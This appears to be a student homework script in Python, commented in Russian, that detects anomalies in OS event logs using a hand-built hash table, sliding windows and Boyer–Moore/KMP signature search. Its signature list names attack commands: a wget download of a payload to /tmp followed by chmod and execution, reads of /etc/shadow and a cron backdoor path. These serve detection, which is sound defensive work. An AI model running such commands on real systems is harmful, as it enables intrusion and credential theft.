#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ДЗ 3 (КИМ-03). Обнаружение аномалий в журналах событий ОС (кейс ГК «Астра»).

Студент: Данилов Всеволод Александрович
Группа:  БВТ2503
Вариант: 8 (seed = 30 + 8 = 38)

Скрипт реализует:
  1. Собственную хеш-таблицу с цепочечным хешированием (ЛР 8) и полиномиальной
     хеш-функцией для агрегации частот (process, event_type).
  2. Однопроходный поиск всплесковых аномалий скользящим окном 10 с методом
     двух указателей.
  3. Поиск сигнатур в поле details алгоритмом Бойера–Мура (правила плохого
     символа и хорошего суффикса с учётом перекрывающихся вхождений), а также
     реализацию КМП и наивного поиска для сравнительного анализа.
  4. Четырёхшаговую верификацию (docs/ai-verification.md) в self_check(),
     бенчмарки этапов на размерах n in {1000, 3000, 10000, 30000, 100000}
     по методике docs/reproducibility.md и построение графиков
     dz03_graphs_variant8.png.
  5. Итоговую верификацию детектора по файлу-ответу (Precision, Recall, F1)
     с детальным разбором TP/FP/FN.

Запуск:
    python dz03_log_anomalies.py --variant 8
    python dz03_log_anomalies.py --variant 8 --log ../data/generated/logs_events.csv --answers ../data/generated/logs_answers.json
"""
from __future__ import annotations

import argparse
import json
import random
import statistics
import sys
import time
from collections import Counter
from datetime import datetime
from pathlib import Path
from typing import Iterable

import matplotlib.pyplot as plt
import numpy as np

if hasattr(sys.stdout, "reconfigure"):
    sys.stdout.reconfigure(encoding="utf-8")

# Запись журнала: (timestamp_sec, process, event_type, details)
Record = tuple[float, str, str, str]

WINDOW = 10.0  # ширина скользящего окна, секунд (фиксирована КИМ-03)
DEFAULT_THRESHOLD = 20  # порог всплеска событий одного типа за 10 с
MONITORED_BURST_TYPES: tuple[str, ...] = ("login", "net_conn", "exec")

# Набор сигнатур (индикаторов компрометации) в поле details для ОС Astra/Linux
DEFAULT_SIGNATURES: list[str] = [
    "cmd=wget http://198.51.100.7/payload.bin -O /tmp/.cache.bin",
    "cmd=chmod +x /tmp/.cache.bin",
    "cmd=/tmp/.cache.bin",
    "path=/etc/shadow",
    "target=root method=sudo-misconfig",
    "path=/etc/cron.d/backdoor",
]

# ---------------------------------------------------------------------------
# 1. Хеш-таблица с цепочечным хешированием (ЛР 8)
# ---------------------------------------------------------------------------

HASH_BASE = 31
TUPLE_BASE = 1_000_003
HASH_MOD = 2_147_483_647  # простое число Мерсенна 2^31 - 1 (без длинной арифметики)


class HashTable:
    """Хеш-таблица «ключ -> значение» с отдельными цепочками (из ЛР 8).

    Инварианты:
      1) каждый ключ лежит в цепочке своего бакета _index(key);
      2) число элементов равно сумме длин цепочек;
      3) ключи в таблице не дублируются;
      4) после вставки при max_load_factor < inf выполняется size / capacity <= max_load_factor.
    """

    def __init__(self, capacity: int = 8, max_load_factor: float = 0.75) -> None:
        if capacity <= 0:
            raise ValueError("capacity должно быть положительным")
        self.capacity = capacity
        self.size = 0
        self.max_load_factor = max_load_factor
        self.buckets: list[list[tuple[object, object]]] = [[] for _ in range(capacity)]

    def _hash_value(self, key: object) -> int:
        """Полиномиальная хеш-функция без обращения к встроенному hash()."""
        if isinstance(key, str):
            h = 0
            for ch in key:
                h = (h * HASH_BASE + ord(ch)) % HASH_MOD
            return h
        if isinstance(key, tuple):
            h = 17
            for item in key:
                h = (h * TUPLE_BASE + self._hash_value(item)) % HASH_MOD
            return h
        if isinstance(key, int):
            return key % HASH_MOD
        # Запасной вариант для прочих неизменяемых объектов
        h = 0
        for ch in repr(key):
            h = (h * HASH_BASE + ord(ch)) % HASH_MOD
        return h

    def _index(self, key: object) -> int:
        """Индекс бакета для ключа. Сложность: O(L), где L — длина ключа."""
        return self._hash_value(key) % self.capacity

    @property
    def load_factor(self) -> float:
        """Текущий коэффициент загрузки alpha = size / capacity."""
        return self.size / self.capacity

    def _rehash(self) -> None:
        """Удвоение числа бакетов и перераспределение всех пар. Сложность: O(N + M)."""
        old_buckets = self.buckets
        self.capacity *= 2
        self.buckets = [[] for _ in range(self.capacity)]
        for bucket in old_buckets:
            for key, value in bucket:
                idx = self._index(key)
                self.buckets[idx].append((key, value))

    def put(self, key: object, value: object) -> None:
        """Вставка или обновление; при alpha > max_load_factor — рехеширование.

        Амортизированная сложность: O(1) при ограниченном alpha <= 0.75 и равномерном хеше.
        """
        idx = self._index(key)
        bucket = self.buckets[idx]
        for i, (existing_key, _existing_val) in enumerate(bucket):
            if existing_key == key:
                bucket[i] = (key, value)
                return
        bucket.append((key, value))
        self.size += 1
        if self.load_factor > self.max_load_factor:
            self._rehash()

    def get(self, key: object, default: object = None) -> object:
        """Значение по ключу либо default. Ожидаемая сложность: O(1 + alpha) = O(1)."""
        idx = self._index(key)
        for existing_key, value in self.buckets[idx]:
            if existing_key == key:
                return value
        return default

    def items(self) -> list[tuple[object, object]]:
        """Все пары (ключ, значение) из всех цепочек. Сложность: O(N + M)."""
        result: list[tuple[object, object]] = []
        for bucket in self.buckets:
            result.extend(bucket)
        return result

    def chain_lengths(self) -> list[int]:
        """Длины всех цепочек таблицы."""
        return [len(bucket) for bucket in self.buckets]

    def check_invariants(self) -> None:
        """Проверка структурных инвариантов хеш-таблицы."""
        seen: set[object] = set()
        total = 0
        for bucket_idx, bucket in enumerate(self.buckets):
            total += len(bucket)
            for key, _val in bucket:
                assert self._index(key) == bucket_idx, (
                    f"Ключ {key!r} оказался в бакете {bucket_idx}, ожидался {self._index(key)}"
                )
                assert key not in seen, f"Дубликат ключа {key!r} в хеш-таблице"
                seen.add(key)
        assert total == self.size, f"Сумма длин цепочек {total} != size {self.size}"
        assert self.load_factor <= self.max_load_factor + 1e-12, (
            f"Превышен max_load_factor: {self.load_factor:.3f} > {self.max_load_factor}"
        )


# ---------------------------------------------------------------------------
# 2. Этапы детектора аномалий
# ---------------------------------------------------------------------------


def parse_log(path: str) -> list[Record]:
    """Чтение журнала CSV «timestamp;process;event_type;details».

    Поддерживает как вещественные timestamp (секунды), так и ISO-8601 строки
    формата генератора scripts/generate_data.py (переводит в секунды от начала
    журнала). Возвращает список записей (float, str, str, str).
    """
    records: list[Record] = []
    t0_dt: datetime | None = None
    with open(path, "r", encoding="utf-8") as fh:
        for line_no, raw in enumerate(fh):
            line = raw.rstrip("\r\n")
            if not line:
                continue
            if line_no == 0 and line.startswith("timestamp;"):
                continue
            parts = line.split(";")
            if len(parts) != 4:
                raise ValueError(f"Строка {line_no + 1} имеет {len(parts)} полей вместо 4: {line!r}")
            ts_str, process, event_type, details = parts
            try:
                ts = float(ts_str)
            except ValueError:
                dt = datetime.fromisoformat(ts_str)
                if t0_dt is None:
                    t0_dt = dt
                ts = (dt - t0_dt).total_seconds()
            records.append((ts, process, event_type, details))
    return records


def event_frequencies(records: list[Record]) -> HashTable:
    """Частоты типов событий по процессам: ключ (process, event_type) -> счётчик.

    Реализуется ТОЛЬКО на собственной HashTable.
    Амортизированная сложность: O(n) для журнала из n записей.
    """
    ht = HashTable()
    for _ts, process, event_type, _details in records:
        key = (process, event_type)
        current = ht.get(key, 0)
        ht.put(key, int(current) + 1)  # type: ignore[arg-type]
    return ht


def burst_windows(
    records: list[Record],
    event_type: str,
    window: float,
    threshold: int,
) -> list[tuple[float, float, int]]:
    """Всплесковые аномалии: окна [t; t + window), где событий заданного типа > threshold.

    Реализовано за ОДИН проход методом двух указателей.
    Сложность: O(n) по времени и O(k) по памяти, где k <= n — число событий типа event_type.
    """
    times = [t for (t, _p, e, _d) in records if e == event_type]
    result: list[tuple[float, float, int]] = []
    start_idx = 0
    right = 0
    n_times = len(times)
    for left in range(n_times):
        t_start = times[left]
        # При совпадающих временных метках левая граница [t_start; t_start + window)
        # включает все события с тем же timestamp, что и текущее.
        if left > 0 and times[left] != times[left - 1]:
            start_idx = left
        t_end = t_start + window
        while right < n_times and times[right] < t_end:
            right += 1
        cnt = right - start_idx
        if cnt > threshold:
            result.append((t_start, t_end, cnt))
    return result


def burst_anomaly_details(
    records: list[Record],
    event_type: str,
    window: float,
    threshold: int,
) -> tuple[list[tuple[float, float, int, int, int]], set[int]]:
    """Расширенный однопроходный поиск всплесков с возвратом номеров строк журнала.

    Возвращает:
      - список кортежей (t_start, t_end, count, first_row_idx, last_row_idx)
        для каждого аномального окна;
      - множество 0-based индексов строк журнала, попавших в аномальные окна.
    Сложность: строго O(n) по времени (благодаря указателю marked_until).
    """
    indexed_times = [(idx, t) for idx, (t, _p, e, _d) in enumerate(records) if e == event_type]
    windows: list[tuple[float, float, int, int, int]] = []
    found_rows: set[int] = set()
    start_idx = 0
    right = 0
    marked_until = 0
    n_times = len(indexed_times)

    for left in range(n_times):
        t_start = indexed_times[left][1]
        if left > 0 and t_start != indexed_times[left - 1][1]:
            start_idx = left
        t_end = t_start + window
        while right < n_times and indexed_times[right][1] < t_end:
            right += 1
        cnt = right - start_idx
        if cnt > threshold:
            first_row = indexed_times[start_idx][0]
            last_row = indexed_times[right - 1][0]
            windows.append((t_start, t_end, cnt, first_row, last_row))
            pos = max(start_idx, marked_until)
            while pos < right:
                found_rows.add(indexed_times[pos][0])
                pos += 1
            if right > marked_until:
                marked_until = right

    return windows, found_rows


def group_burst_episodes(
    windows: list[tuple[float, float, int, int, int]],
) -> list[dict[str, object]]:
    """Агрегирует пересекающиеся аномальные окна в связные эпизоды всплесков для отчёта."""
    if not windows:
        return []
    episodes: list[dict[str, object]] = []
    cur_t_start, cur_t_end, max_cnt, min_idx, max_idx = windows[0]
    win_count = 1
    for t_start, t_end, cnt, first_idx, last_idx in windows[1:]:
        if first_idx <= max_idx + 1:
            cur_t_end = max(cur_t_end, t_end)
            max_idx = max(max_idx, last_idx)
            max_cnt = max(max_cnt, cnt)
            win_count += 1
        else:
            episodes.append({
                "start_index": min_idx,
                "end_index": max_idx,
                "t_start": cur_t_start,
                "t_end": cur_t_end,
                "max_count": max_cnt,
                "windows_count": win_count,
            })
            cur_t_start, cur_t_end, max_cnt, min_idx, max_idx = t_start, t_end, cnt, first_idx, last_idx
            win_count = 1
    episodes.append({
        "start_index": min_idx,
        "end_index": max_idx,
        "t_start": cur_t_start,
        "t_end": cur_t_end,
        "max_count": max_cnt,
        "windows_count": win_count,
    })
    return episodes


# ---------------------------------------------------------------------------
# 2а. Поиск подстрок: Бойер–Мур (основной) + КМП и наивный (для сравнения)
# ---------------------------------------------------------------------------


def _bad_char_table(pattern: str) -> dict[str, int]:
    """Таблица плохого символа: последнее вхождение каждого символа в pattern."""
    table: dict[str, int] = {}
    for idx, ch in enumerate(pattern):
        table[ch] = idx
    return table


def _good_suffix_table(pattern: str) -> list[int]:
    """Таблица хорошего суффикса длины m + 1 для сдвига при несовпадении и полном совпадении.

    shift[j + 1] — безопасный сдвиг при несовпадении в позиции j (0 <= j < m).
    shift[0]     — период шаблона (сдвиг после полного совпадения для сохранения перекрытий).
    Сложность построения: O(m).
    """
    m = len(pattern)
    shift = [0] * (m + 1)
    bpos = [0] * (m + 1)

    i = m
    j = m + 1
    bpos[i] = j
    while i > 0:
        while j <= m and pattern[i - 1] != pattern[j - 1]:
            if shift[j] == 0:
                shift[j] = j - i
            j = bpos[j]
        i -= 1
        j -= 1
        bpos[i] = j

    j = bpos[0]
    for i in range(m + 1):
        if shift[i] == 0:
            shift[i] = j
        if i == j:
            j = bpos[j]

    return shift


def _boyer_moore_compiled(
    text: str,
    pattern: str,
    bad_char: dict[str, int],
    good_suffix: list[int],
) -> tuple[list[int], int]:
    """Поиск Бойера–Мура (плохой символ + хороший суффикс) с подсчётом сравнений."""
    n = len(text)
    m = len(pattern)
    if m == 0 or m > n:
        return [], 0

    positions: list[int] = []
    comparisons = 0
    s = 0
    while s <= n - m:
        j = m - 1
        while j >= 0:
            comparisons += 1
            if pattern[j] != text[s + j]:
                break
            j -= 1
        if j < 0:
            positions.append(s)
            s += good_suffix[0]
        else:
            bc_shift = j - bad_char.get(text[s + j], -1)
            gs_shift = good_suffix[j + 1]
            s += max(1, bc_shift, gs_shift)
    return positions, comparisons


def boyer_moore_search(text: str, pattern: str) -> tuple[list[int], int]:
    """Поиск Бойера–Мура с возвратом (позиции_вхождений, число_сравнений)."""
    if not pattern or len(pattern) > len(text):
        return [], 0
    return _boyer_moore_compiled(
        text, pattern, _bad_char_table(pattern), _good_suffix_table(pattern)
    )


def find_all(text: str, pattern: str) -> list[int]:
    """Все вхождения pattern в text, включая перекрывающиеся (Бойер–Мур).

    Сложность:
      - препроцессинг: O(m + |Sigma_P|) по времени и памяти;
      - поиск в среднем (большой алфавит, длинные сигнатуры): O(n / m) сравнений;
      - в худшем случае с правилом хорошего суффикса: O(n + m).
    """
    positions, _ = boyer_moore_search(text, pattern)
    return positions


def _prefix_function(pattern: str) -> list[int]:
    """Префикс-функция для КМП за время O(m)."""
    m = len(pattern)
    pi = [0] * m
    j = 0
    for i in range(1, m):
        while j > 0 and pattern[i] != pattern[j]:
            j = pi[j - 1]
        if pattern[i] == pattern[j]:
            j += 1
        pi[i] = j
    return pi


def _kmp_compiled(text: str, pattern: str, pi: list[int]) -> tuple[list[int], int]:
    """КМП с предвычисленной префикс-функцией и подсчётом сравнений символов."""
    n = len(text)
    m = len(pattern)
    if m == 0 or m > n:
        return [], 0
    positions: list[int] = []
    comparisons = 0
    j = 0
    for i in range(n):
        while j > 0:
            comparisons += 1
            if text[i] == pattern[j]:
                break
            j = pi[j - 1]
        else:
            comparisons += 1
            if text[i] == pattern[j]:
                j += 1
                if j == m:
                    positions.append(i - m + 1)
                    j = pi[j - 1]
            continue
        # Ветвь, когда break сработал на равенстве text[i] == pattern[j]
        j += 1
        if j == m:
            positions.append(i - m + 1)
            j = pi[j - 1]
    return positions, comparisons


def kmp_search(text: str, pattern: str) -> tuple[list[int], int]:
    """Поиск Кнута–Морриса–Пратта с учётом перекрывающихся вхождений."""
    if not pattern or len(pattern) > len(text):
        return [], 0
    return _kmp_compiled(text, pattern, _prefix_function(pattern))


def naive_search(text: str, pattern: str) -> tuple[list[int], int]:
    """Наивный поиск подстроки с подсчётом сравнений (для сравнения с БМ и КМП)."""
    n = len(text)
    m = len(pattern)
    if m == 0 or m > n:
        return [], 0
    positions: list[int] = []
    comparisons = 0
    for s in range(n - m + 1):
        matched = True
        for j in range(m):
            comparisons += 1
            if text[s + j] != pattern[j]:
                matched = False
                break
        if matched:
            positions.append(s)
    return positions, comparisons


def find_signatures(
    records: list[Record],
    signatures: list[str],
) -> list[tuple[int, str, int]]:
    """Сигнатурные аномалии: вхождения сигнатур в поле details.

    Прекомпилирует таблицы Бойера–Мура один раз на каждую сигнатуру, затем
    проходит по записям в порядке журнала. Возвращает (индекс_строки, сигнатура, позиция).
    """
    compiled = [
        (sig, _bad_char_table(sig), _good_suffix_table(sig))
        for sig in signatures
        if sig
    ]
    found: list[tuple[int, str, int]] = []
    for row_idx, (_ts, _proc, _etype, details) in enumerate(records):
        for sig, bc, gs in compiled:
            positions, _ = _boyer_moore_compiled(details, sig, bc, gs)
            for pos in positions:
                found.append((row_idx, sig, pos))
    return found


def find_signatures_kmp(
    records: list[Record],
    signatures: list[str],
) -> tuple[list[tuple[int, str, int]], int]:
    """Вариант поиска сигнатур через КМП — для экспериментального сравнения с Бойером–Муром."""
    compiled = [(sig, _prefix_function(sig)) for sig in signatures if sig]
    found: list[tuple[int, str, int]] = []
    total_cmp = 0
    for row_idx, (_ts, _proc, _etype, details) in enumerate(records):
        for sig, pi in compiled:
            positions, cmp_cnt = _kmp_compiled(details, sig, pi)
            total_cmp += cmp_cnt
            for pos in positions:
                found.append((row_idx, sig, pos))
    return found, total_cmp


def find_signatures_bm_stats(
    records: list[Record],
    signatures: list[str],
) -> tuple[list[tuple[int, str, int]], int]:
    """Поиск сигнатур Бойером–Муром с возвратом суммарного числа сравнений символов."""
    compiled = [
        (sig, _bad_char_table(sig), _good_suffix_table(sig))
        for sig in signatures
        if sig
    ]
    found: list[tuple[int, str, int]] = []
    total_cmp = 0
    for row_idx, (_ts, _proc, _etype, details) in enumerate(records):
        for sig, bc, gs in compiled:
            positions, cmp_cnt = _boyer_moore_compiled(details, sig, bc, gs)
            total_cmp += cmp_cnt
            for pos in positions:
                found.append((row_idx, sig, pos))
    return found, total_cmp


def find_signatures_naive_stats(
    records: list[Record],
    signatures: list[str],
) -> tuple[list[tuple[int, str, int]], int]:
    """Наивный поиск сигнатур с возвратом суммарного числа сравнений символов."""
    sigs = [sig for sig in signatures if sig]
    found: list[tuple[int, str, int]] = []
    total_cmp = 0
    for row_idx, (_ts, _proc, _etype, details) in enumerate(records):
        for sig in sigs:
            positions, cmp_cnt = naive_search(details, sig)
            total_cmp += cmp_cnt
            for pos in positions:
                found.append((row_idx, sig, pos))
    return found, total_cmp


def load_answer_positions(path: str) -> set[int]:
    """Чтение файла-ответа генератора: номера строк журнала (0-based) с аномалиями.

    Используется ТОЛЬКО для итоговой верификации детектора (шаг 6 КИМ-03).
    """
    p = Path(path)
    text = p.read_text(encoding="utf-8").strip()
    if not text:
        return set()
    if p.suffix.lower() == ".json" or text.startswith("{"):
        data = json.loads(text)
        positions: set[int] = set()
        for burst in data.get("bursts", []):
            positions.update(range(int(burst["start_index"]), int(burst["end_index"]) + 1))
        for sig in data.get("signatures", []):
            positions.update(int(idx) for idx in sig.get("indices", []))
        return positions

    # Запасной разбор текстового/CSV-формата (целое число или список в строке)
    positions = set()
    for line in text.splitlines():
        line = line.strip()
        if not line or line.startswith("#") or not line[0].isdigit():
            continue
        positions.add(int(line.split(";")[0].split(",")[0]))
    return positions


def detector_metrics(
    found_lines: set[int],
    answer_lines: set[int],
) -> tuple[float, float]:
    """Точность (Precision) и полнота (Recall) детектора по файлу-ответу."""
    tp = len(found_lines & answer_lines)
    precision = tp / len(found_lines) if found_lines else 0.0
    recall = tp / len(answer_lines) if answer_lines else 0.0
    return precision, recall


# ---------------------------------------------------------------------------
# 3. Наивные эталоны для сверки (шаг 3 методики верификации)
# ---------------------------------------------------------------------------


def _naive_substring_positions(text: str, pattern: str) -> list[int]:
    """Эталон для поиска сигнатур: все вхождения через str.find (с перекрытиями)."""
    if not pattern:
        return []
    positions: list[int] = []
    start = 0
    while True:
        i = text.find(pattern, start)
        if i == -1:
            return positions
        positions.append(i)
        start = i + 1


def _naive_burst_windows(
    records: list[Record],
    event_type: str,
    window: float,
    threshold: int,
) -> list[tuple[float, float, int]]:
    """Наивный эталон окон: двойной цикл O(k^2) — только для сверки на малых данных."""
    times = [t for (t, _p, e, _d) in records if e == event_type]
    result: list[tuple[float, float, int]] = []
    for t0 in times:
        cnt = sum(1 for t in times if t0 <= t < t0 + window)
        if cnt > threshold:
            result.append((t0, t0 + window, cnt))
    return result


# ---------------------------------------------------------------------------
# 4. Репрезентативные тесты и инварианты (шаги 1–3 методики верификации)
# ---------------------------------------------------------------------------


def self_check() -> None:
    """Граничные, вырожденные и типовые тесты + сверка с эталонами стандартной библиотеки."""
    # --- 1. Хеш-таблица: граничные случаи, инварианты, рехеш и сверка с dict ---
    ht = HashTable()
    assert ht.get(("sshd", "AUTH_FAIL")) is None
    assert ht.items() == []
    ht.check_invariants()

    ht.put(("sshd", "AUTH_FAIL"), 1)
    ht.put(("sshd", "AUTH_FAIL"), 2)
    assert ht.get(("sshd", "AUTH_FAIL")) == 2
    assert ht.size == 1
    assert len(ht.items()) == 1
    ht.check_invariants()

    rng = random.Random(0)
    reference: dict = {}
    ht2 = HashTable()
    for _ in range(600):
        key = (f"proc{rng.randint(0, 14)}", f"ev{rng.randint(0, 6)}")
        value = rng.randint(0, 1000)
        reference[key] = value
        ht2.put(key, value)
    ht2.check_invariants()
    assert sorted(ht2.items()) == sorted(reference.items())

    # --- 2. Частоты: пустой журнал, один элемент и сверка с collections.Counter ---
    assert event_frequencies([]).items() == []
    demo: list[Record] = [
        (0.0, "init", "START", "boot sequence"),
        (1.5, "sshd", "AUTH_FAIL", "invalid password for root"),
        (2.0, "sshd", "AUTH_FAIL", "invalid password for admin"),
        (3.2, "cron", "EXEC", "job=backup"),
    ]
    ref = Counter((p, e) for (_t, p, e, _d) in demo)
    ht_demo = event_frequencies(demo)
    ht_demo.check_invariants()
    assert sorted(ht_demo.items()) == sorted(ref.items())

    # --- 3. Скользящее окно: граничные случаи, исключение правой границы и сверка с эталоном ---
    assert burst_windows([], "AUTH_FAIL", WINDOW, 3) == []
    assert burst_windows([(0.0, "sshd", "AUTH_FAIL", "x")], "AUTH_FAIL", WINDOW, 0) == [
        (0.0, 10.0, 1)
    ]
    # Правая граница [t; t + 10) полуоткрыта: событие ровно на t + 10.0 не входит в окно
    boundary = [(0.0, "sshd", "AUTH_FAIL", "x"), (10.0, "sshd", "AUTH_FAIL", "x")]
    assert burst_windows(boundary, "AUTH_FAIL", WINDOW, 1) == []

    burst = [(float(i), "sshd", "AUTH_FAIL", "x") for i in range(6)]
    quiet = [(100.0 + 20.0 * i, "sshd", "AUTH_FAIL", "x") for i in range(4)]
    events = burst + quiet
    assert burst_windows(events, "AUTH_FAIL", WINDOW, 4) == _naive_burst_windows(
        events, "AUTH_FAIL", WINDOW, 4
    )
    assert burst_windows(quiet, "AUTH_FAIL", WINDOW, 1) == []

    # Property-based сверка скользящего окна на 150 случайных последовательностях с повторами t
    for _ in range(150):
        n_ev = rng.randint(0, 60)
        ts_list = sorted(float(rng.randint(0, 35)) for _ in range(n_ev))
        rand_recs: list[Record] = [
            (ts, "sshd", rng.choice(("login", "exec")), "d") for ts in ts_list
        ]
        thr = rng.randint(0, 8)
        got_w = burst_windows(rand_recs, "login", WINDOW, thr)
        exp_w = _naive_burst_windows(rand_recs, "login", WINDOW, thr)
        assert got_w == exp_w, f"Расхождение burst_windows: {got_w} != {exp_w}"

    # --- 4. Поиск сигнатур: перекрытия, граничные случаи и сверка БМ/КМП с str.find ---
    text = "abababa segfault at 0xdead segfault"
    for pattern in ("aba", "segfault", "нет такой строки", "a", ""):
        expected = _naive_substring_positions(text, pattern)
        assert find_all(text, pattern) == expected
        assert kmp_search(text, pattern)[0] == expected
        assert naive_search(text, pattern)[0] == expected

    rec: list[Record] = [(0.0, "kernel", "MSG", text)]
    assert [(0, "segfault", 8), (0, "segfault", 27)] == find_signatures(rec, ["segfault"])

    # Проверка перекрывающихся вхождений и вырожденных строк на 500 случайных тестах (малый алфавит)
    for pat in ("aa", "aba", "aabaa", "abcabc"):
        t_rep = "aaaaaaaaabaaabaabaaabcabcabc"
        exp = _naive_substring_positions(t_rep, pat)
        assert find_all(t_rep, pat) == exp
        assert kmp_search(t_rep, pat)[0] == exp

    for _ in range(500):
        t_rand = "".join(rng.choice("ab") for _ in range(rng.randint(0, 60)))
        p_rand = "".join(rng.choice("ab") for _ in range(rng.randint(1, 6)))
        exp = _naive_substring_positions(t_rand, p_rand)
        assert find_all(t_rand, p_rand) == exp
        assert kmp_search(t_rand, p_rand)[0] == exp
        assert naive_search(t_rand, p_rand)[0] == exp

    # --- 5. Метрики детектора ---
    precision, recall = detector_metrics({1, 2, 3}, {2, 3, 4})
    assert abs(precision - 2 / 3) < 1e-9 and abs(recall - 2 / 3) < 1e-9
    assert detector_metrics(set(), {1}) == (0.0, 0.0)
    assert detector_metrics({1}, set()) == (0.0, 0.0)
    assert detector_metrics({1, 2}, {1, 2}) == (1.0, 1.0)

    print("self_check: OK (все инварианты, граничные, 150 оконных и 500 подстроковых проверок пройдены)")


# ---------------------------------------------------------------------------
# 5. Поиск или генерация данных варианта
# ---------------------------------------------------------------------------


def resolve_data_paths(
    variant: int,
    log_arg: str | None,
    answers_arg: str | None,
) -> tuple[Path, Path | None]:
    """Определяет пути к журналу и файлу-ответу варианта."""
    if log_arg:
        return Path(log_arg), Path(answers_arg) if answers_arg else None

    repo_root = Path(__file__).resolve().parent.parent
    gen_dir = repo_root / "data" / "generated"
    log_path = gen_dir / "logs_events.csv"
    ans_path = gen_dir / "logs_answers.json"
    manifest_path = gen_dir / "manifest.json"

    if log_path.is_file() and manifest_path.is_file():
        try:
            manifest = json.loads(manifest_path.read_text(encoding="utf-8"))
            if manifest.get("variant") == variant and "logs" in manifest.get("sets", []):
                return log_path, (ans_path if ans_path.is_file() else None)
        except (OSError, json.JSONDecodeError):
            pass

    raise FileNotFoundError(
        f"Не найден журнал варианта {variant} в {gen_dir}. "
        "Укажите --log и --answers явно или сгенерируйте данные."
    )


# ---------------------------------------------------------------------------
# 6. Бенчмарки этапов (методика — docs/reproducibility.md)
# ---------------------------------------------------------------------------

REPEATS = 5


def bench(fn, *args) -> float:
    """Медиана времени выполнения fn(*args) по REPEATS запускам с 1 прогревом."""
    fn(*args)  # прогрев — не учитывается
    times: list[float] = []
    for _ in range(REPEATS):
        t0 = time.perf_counter()
        fn(*args)
        times.append(time.perf_counter() - t0)
    return statistics.median(times)


def loglog_slope(xs: Iterable[int], ys: Iterable[float]) -> float:
    """Наклон регрессии log(y) = k * log(x) + b."""
    lx = np.log(np.asarray(list(xs), dtype=float))
    ly = np.log(np.asarray(list(ys), dtype=float))
    k, _ = np.polyfit(lx, ly, 1)
    return float(k)


def run_benchmarks(records: list[Record]) -> dict[str, object]:
    """Замеры этапов детектора и сравнение с эталонами/альтернативами."""
    sizes = [n for n in (1_000, 3_000, 10_000, 30_000, 100_000) if n <= len(records)]
    naive_window_sizes = [n for n in sizes if n <= 30_000]

    t_freq_ht: list[float] = []
    t_freq_counter: list[float] = []
    t_window_2ptr: list[float] = []
    t_window_naive: list[float] = []
    t_sig_bm: list[float] = []
    t_sig_kmp: list[float] = []
    t_sig_naive: list[float] = []
    cmp_bm: list[int] = []
    cmp_kmp: list[int] = []
    cmp_naive: list[int] = []

    print("\n=== БЕНЧМАРК ЭТАПОВ ДЕТЕКТОРА (прогрев=1, REPEATS=5, медиана) ===")
    header = (
        f"{'n':>8} {'freq_HT(c)':>11} {'Counter(c)':>11} "
        f"{'win_2ptr(c)':>12} {'win_naive(c)':>13} "
        f"{'sig_BM(c)':>10} {'sig_KMP(c)':>11}"
    )
    print(header)
    print("-" * len(header))

    for n in sizes:
        prefix = records[:n]
        tf_ht = bench(event_frequencies, prefix)
        tf_cnt = bench(lambda recs: Counter((p, e) for (_t, p, e, _d) in recs), prefix)
        tw_2p = bench(burst_windows, prefix, "login", WINDOW, DEFAULT_THRESHOLD)
        tw_nv = (
            bench(_naive_burst_windows, prefix, "login", WINDOW, DEFAULT_THRESHOLD)
            if n in naive_window_sizes
            else float("nan")
        )
        ts_bm = bench(find_signatures, prefix, DEFAULT_SIGNATURES)
        ts_kmp = bench(find_signatures_kmp, prefix, DEFAULT_SIGNATURES)
        ts_nv = (
            bench(find_signatures_naive_stats, prefix, DEFAULT_SIGNATURES)
            if n <= 30_000
            else float("nan")
        )

        _, c_bm = find_signatures_bm_stats(prefix, DEFAULT_SIGNATURES)
        _, c_kmp = find_signatures_kmp(prefix, DEFAULT_SIGNATURES)
        _, c_nv = find_signatures_naive_stats(prefix, DEFAULT_SIGNATURES)

        t_freq_ht.append(tf_ht)
        t_freq_counter.append(tf_cnt)
        t_window_2ptr.append(tw_2p)
        if n in naive_window_sizes:
            t_window_naive.append(tw_nv)
        t_sig_bm.append(ts_bm)
        t_sig_kmp.append(ts_kmp)
        if n <= 30_000:
            t_sig_naive.append(ts_nv)
        cmp_bm.append(c_bm)
        cmp_kmp.append(c_kmp)
        cmp_naive.append(c_nv)

        nv_str = f"{tw_nv:>13.6f}" if n in naive_window_sizes else f"{'—':>13}"
        print(
            f"{n:>8} {tf_ht:>11.6f} {tf_cnt:>11.6f} "
            f"{tw_2p:>12.6f} {nv_str} "
            f"{ts_bm:>10.6f} {ts_kmp:>11.6f}"
        )

    slope_freq = loglog_slope(sizes, t_freq_ht)
    slope_win_2p = loglog_slope(sizes, t_window_2ptr)
    slope_win_nv = loglog_slope(naive_window_sizes, t_window_naive)
    slope_sig_bm = loglog_slope(sizes, t_sig_bm)
    slope_sig_kmp = loglog_slope(sizes, t_sig_kmp)

    print(
        f"\nLog-log наклоны: freq_HT k={slope_freq:.3f}, "
        f"win_2ptr k={slope_win_2p:.3f}, win_naive k={slope_win_nv:.3f}, "
        f"sig_BM k={slope_sig_bm:.3f}, sig_KMP k={slope_sig_kmp:.3f}"
    )
    print(
        f"Сравнения символов при n={sizes[-1]}: "
        f"Бойер–Мур={cmp_bm[-1]:,}, КМП={cmp_kmp[-1]:,}, Наивный={cmp_naive[-1]:,} "
        f"(выигрыш БМ над КМП по сравнениям: {cmp_kmp[-1] / cmp_bm[-1]:.2f}x)"
    )

    return {
        "sizes": sizes,
        "naive_window_sizes": naive_window_sizes,
        "t_freq_ht": t_freq_ht,
        "t_freq_counter": t_freq_counter,
        "t_window_2ptr": t_window_2ptr,
        "t_window_naive": t_window_naive,
        "t_sig_bm": t_sig_bm,
        "t_sig_kmp": t_sig_kmp,
        "t_sig_naive": t_sig_naive,
        "cmp_bm": cmp_bm,
        "cmp_kmp": cmp_kmp,
        "cmp_naive": cmp_naive,
        "slopes": {
            "freq_ht": slope_freq,
            "win_2ptr": slope_win_2p,
            "win_naive": slope_win_nv,
            "sig_bm": slope_sig_bm,
            "sig_kmp": slope_sig_kmp,
        },
    }


# ---------------------------------------------------------------------------
# 7. Построение графиков
# ---------------------------------------------------------------------------


def plot_results(
    bench_data: dict[str, object],
    threshold_sweep: list[tuple[int, float, float, float, int, int, int]],
    variant: int,
    seed: int,
) -> Path:
    """Строит сводный 4-панельный рисунок результатов ДЗ 3 и сохраняет PNG."""
    plt.rcParams.update({"font.size": 9.5, "axes.grid": True, "grid.alpha": 0.35})
    fig, axes = plt.subplots(2, 2, figsize=(14.5, 10.5), dpi=150)

    sizes: list[int] = bench_data["sizes"]  # type: ignore[assignment]
    nw_sizes: list[int] = bench_data["naive_window_sizes"]  # type: ignore[assignment]
